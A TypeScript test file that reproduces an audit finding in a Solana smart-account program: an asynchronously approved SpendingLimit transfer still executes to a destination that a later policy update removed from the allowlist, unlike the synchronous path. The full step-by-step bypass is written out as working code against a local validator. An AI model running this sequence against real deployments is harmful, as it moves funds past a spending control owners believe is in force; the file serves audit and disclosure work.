import * as smartAccount from "@sqds/smart-account";
import * as web3 from "@solana/web3.js";
import assert from "assert";
import {
  createAutonomousMultisig,
  createLocalhostConnection,
  createMintAndTransferTo,
  generateSmartAccountSigners,
  getTestProgramId,
  TestMembers,
} from "../../utils";
import { AccountMeta } from "@solana/web3.js";
import { getSmartAccountPda } from "@sqds/smart-account";
import {
  getAssociatedTokenAddressSync,
  getOrCreateAssociatedTokenAccount,
  TOKEN_PROGRAM_ID,
} from "@solana/spl-token";

const { Policy } = smartAccount.accounts;
const programId = getTestProgramId();
const connection = createLocalhostConnection();

// --- AUDIT REPRODUCER (Finding C: SpendingLimit destination allowlist is not
// re-validated on the asynchronous execute path) ---
//
// `SpendingLimitPolicy::validate_payload` enforces `destinations.contains(dest)`.
// It runs at async-CREATE (transaction_create.rs) and on the SYNC execute path
// (transaction_execute_sync.rs), but NOT on the ASYNC execute path
// (transaction_execute.rs calls policy.execute directly). `validate_accounts`
// on the async path only checks that the supplied destination token account is
// owned by payload.destination, never that payload.destination is still in the
// allowlist.
//
// Exploit window: create+approve an async transfer to an allowed destination D1,
// then tighten the allowlist via PolicyUpdate to drop D1. If the approved async
// transaction still executes and lands funds at D1, the tightened allowlist was
// silently ignored on the async path. The contrast: the SYNC path to the same
// D1 is correctly rejected after the update.
describe("Flow / Finding C - async execute skips destination allowlist", () => {
  let members: TestMembers;

  before(async () => {
    members = await generateSmartAccountSigners(connection);
  });

  it("async-approved transfer still lands at a destination removed from the allowlist", async () => {
    const settingsPda = (
      await createAutonomousMultisig({
        connection,
        members,
        threshold: 1,
        timeLock: 0,
        programId,
      })
    )[0];

    const policySeed = 1;

    const [sourceSmartAccountPda] = await getSmartAccountPda({
      settingsPda,
      accountIndex: 0,
      programId,
    });
    // D1: the destination allowed at policy-creation time.
    const [d1SmartAccountPda] = await getSmartAccountPda({
      settingsPda,
      accountIndex: 1,
      programId,
    });
    // D2: the destination the allowlist is later tightened to (D1 removed).
    const [d2SmartAccountPda] = await getSmartAccountPda({
      settingsPda,
      accountIndex: 2,
      programId,
    });

    const [mint, mintDecimals] = await createMintAndTransferTo(
      connection,
      members.voter,
      sourceSmartAccountPda,
      1_000_000_000
    );

    const sourceTokenAccount = getAssociatedTokenAddressSync(
      mint,
      sourceSmartAccountPda,
      true
    );
    const d1TokenAccount = getAssociatedTokenAddressSync(
      mint,
      d1SmartAccountPda,
      true
    );
    await getOrCreateAssociatedTokenAccount(
      connection,
      members.voter,
      mint,
      d1SmartAccountPda,
      true
    );

    // --- Create the SpendingLimit policy allowing ONLY D1 ---
    const policyCreationPayload: smartAccount.generated.PolicyCreationPayload = {
      __kind: "SpendingLimit",
      fields: [
        {
          mint,
          sourceAccountIndex: 0,
          destinations: [d1SmartAccountPda], // <-- D1 allowed
          timeConstraints: {
            start: 0,
            expiration: null,
            period: { __kind: "Daily" },
            accumulateUnused: false,
          },
          quantityConstraints: {
            maxPerPeriod: 1_000_000_000,
            maxPerUse: 250_000_000,
            enforceExactQuantity: true,
          },
          usageState: null,
        },
      ],
    };

    const [policyPda] = smartAccount.getPolicyPda({
      settingsPda,
      policySeed,
      programId,
    });

    let signature = await smartAccount.rpc.createSettingsTransaction({
      connection,
      feePayer: members.proposer,
      settingsPda,
      transactionIndex: BigInt(1),
      creator: members.proposer.publicKey,
      actions: [
        {
          __kind: "PolicyCreate",
          seed: policySeed,
          policyCreationPayload,
          signers: [{ key: members.voter.publicKey, permissions: { mask: 7 } }],
          threshold: 1,
          timeLock: 0,
          startTimestamp: null,
          expirationArgs: null,
        },
      ],
      programId,
    });
    await connection.confirmTransaction(signature);
    signature = await smartAccount.rpc.createProposal({
      connection,
      feePayer: members.proposer,
      settingsPda,
      transactionIndex: BigInt(1),
      creator: members.proposer,
      programId,
    });
    await connection.confirmTransaction(signature);
    signature = await smartAccount.rpc.approveProposal({
      connection,
      feePayer: members.voter,
      settingsPda,
      transactionIndex: BigInt(1),
      signer: members.voter,
      programId,
    });
    await connection.confirmTransaction(signature);
    signature = await smartAccount.rpc.executeSettingsTransaction({
      connection,
      feePayer: members.almighty,
      settingsPda,
      transactionIndex: BigInt(1),
      signer: members.almighty,
      rentPayer: members.almighty,
      policies: [policyPda],
      sendOptions: { skipPreflight: true },
      programId,
    });
    await connection.confirmTransaction(signature);

    // --- Create + approve an ASYNC policy transfer to D1 (allowed at create) ---
    const policyTransactionIndex = BigInt(1);
    const policyPayload: smartAccount.generated.PolicyPayload = {
      __kind: "SpendingLimit",
      fields: [
        { amount: 250_000_000, destination: d1SmartAccountPda, decimals: mintDecimals },
      ],
    };
    signature = await smartAccount.rpc.createPolicyTransaction({
      connection,
      feePayer: members.voter,
      policy: policyPda,
      accountIndex: 0,
      transactionIndex: policyTransactionIndex,
      creator: members.voter.publicKey,
      policyPayload,
      sendOptions: { skipPreflight: true },
      programId,
    });
    await connection.confirmTransaction(signature);
    signature = await smartAccount.rpc.createProposal({
      connection,
      feePayer: members.voter,
      settingsPda: policyPda,
      transactionIndex: policyTransactionIndex,
      creator: members.voter,
      programId,
    });
    await connection.confirmTransaction(signature);
    signature = await smartAccount.rpc.approveProposal({
      connection,
      feePayer: members.voter,
      settingsPda: policyPda,
      transactionIndex: policyTransactionIndex,
      signer: members.voter,
      programId,
    });
    await connection.confirmTransaction(signature);

    // --- Tighten the allowlist: PolicyUpdate so destinations = [D2], dropping D1 ---
    const tightenedPayload: smartAccount.generated.PolicyCreationPayload = {
      __kind: "SpendingLimit",
      fields: [
        {
          mint,
          sourceAccountIndex: 0,
          destinations: [d2SmartAccountPda], // <-- D1 removed
          timeConstraints: {
            start: 0,
            expiration: null,
            period: { __kind: "Daily" },
            accumulateUnused: false,
          },
          quantityConstraints: {
            maxPerPeriod: 1_000_000_000,
            maxPerUse: 250_000_000,
            enforceExactQuantity: true,
          },
          usageState: null,
        },
      ],
    };
    signature = await smartAccount.rpc.createSettingsTransaction({
      connection,
      feePayer: members.proposer,
      settingsPda,
      transactionIndex: BigInt(2),
      creator: members.proposer.publicKey,
      actions: [
        {
          __kind: "PolicyUpdate",
          policy: policyPda,
          signers: [{ key: members.voter.publicKey, permissions: { mask: 7 } }],
          threshold: 1,
          timeLock: 0,
          policyUpdatePayload: tightenedPayload,
          expirationArgs: null,
        },
      ],
      programId,
    });
    await connection.confirmTransaction(signature);
    signature = await smartAccount.rpc.createProposal({
      connection,
      feePayer: members.proposer,
      settingsPda,
      transactionIndex: BigInt(2),
      creator: members.proposer,
      programId,
    });
    await connection.confirmTransaction(signature);
    signature = await smartAccount.rpc.approveProposal({
      connection,
      feePayer: members.voter,
      settingsPda,
      transactionIndex: BigInt(2),
      signer: members.voter,
      programId,
    });
    await connection.confirmTransaction(signature);
    signature = await smartAccount.rpc.executeSettingsTransaction({
      connection,
      feePayer: members.almighty,
      settingsPda,
      transactionIndex: BigInt(2),
      signer: members.almighty,
      rentPayer: members.almighty,
      policies: [policyPda],
      sendOptions: { skipPreflight: true },
      programId,
    });
    await connection.confirmTransaction(signature);

    // Confirm the on-chain allowlist no longer contains D1.
    const policyAccount = await Policy.fromAccountAddress(connection, policyPda);
    const policyJson = JSON.stringify(policyAccount);
    assert.ok(
      policyJson.includes(d2SmartAccountPda.toString()) &&
        !policyJson.includes(d1SmartAccountPda.toString()),
      "precondition: PolicyUpdate should have replaced the allowlist [D1] -> [D2]"
    );

    // Remaining accounts for the transfer target D1 (the now-disallowed destination).
    const remainingAccounts: AccountMeta[] = [
      { pubkey: sourceSmartAccountPda, isWritable: false, isSigner: false },
      { pubkey: sourceTokenAccount, isWritable: true, isSigner: false },
      { pubkey: d1TokenAccount, isWritable: true, isSigner: false },
      { pubkey: mint, isWritable: false, isSigner: false },
      { pubkey: TOKEN_PROGRAM_ID, isWritable: false, isSigner: false },
    ];

    const d1Before = (
      await connection.getTokenAccountBalance(d1TokenAccount)
    ).value.amount;

    // --- ASYNC execute the pre-approved transfer to D1 (allowlist now excludes D1) ---
    let asyncLandedAtDisallowedDest = false;
    let asyncError: any = null;
    try {
      signature = await smartAccount.rpc.executePolicyTransaction({
        connection,
        feePayer: members.voter,
        policy: policyPda,
        transactionIndex: policyTransactionIndex,
        signer: members.voter.publicKey,
        anchorRemainingAccounts: remainingAccounts,
        programId,
      });
      await connection.confirmTransaction(signature);
      const d1After = (
        await connection.getTokenAccountBalance(d1TokenAccount)
      ).value.amount;
      asyncLandedAtDisallowedDest =
        BigInt(d1After) - BigInt(d1Before) === BigInt(250_000_000);
    } catch (e) {
      asyncError = e;
    }

    // --- Contrast: the SYNC path to the same D1 is correctly rejected post-update ---
    const syncRemaining: AccountMeta[] = [
      { pubkey: members.voter.publicKey, isWritable: false, isSigner: true },
      ...remainingAccounts,
    ];
    let syncRejected = false;
    try {
      await smartAccount.rpc.executePolicyPayloadSync({
        connection,
        feePayer: members.voter,
        policy: policyPda,
        accountIndex: 0,
        numSigners: 1,
        policyPayload,
        instruction_accounts: syncRemaining,
        signers: [members.voter],
        programId,
      });
    } catch (e) {
      syncRejected = true;
    }

    console.log("Finding C — async landed at disallowed D1:", asyncLandedAtDisallowedDest);
    console.log("Finding C — async error (if any):", asyncError?.toString?.());
    console.log("Finding C — sync path to D1 rejected:", syncRejected);

    assert.ok(
      syncRejected,
      "control: SYNC execute to D1 should be rejected after D1 is removed from the allowlist (validate_payload)"
    );
    assert.ok(
      asyncLandedAtDisallowedDest,
      "Finding C reproduced: the ASYNC execute path moved funds to D1 after D1 was removed " +
        "from the allowlist — transaction_execute.rs never re-runs validate_payload, so the " +
        "tightened destination allowlist was silently ignored (while the SYNC path correctly rejected it). " +
        "If this assertion fails because the async tx was rejected, the PolicyUpdate invalidation bounds the window — async error above."
    );
  });
});
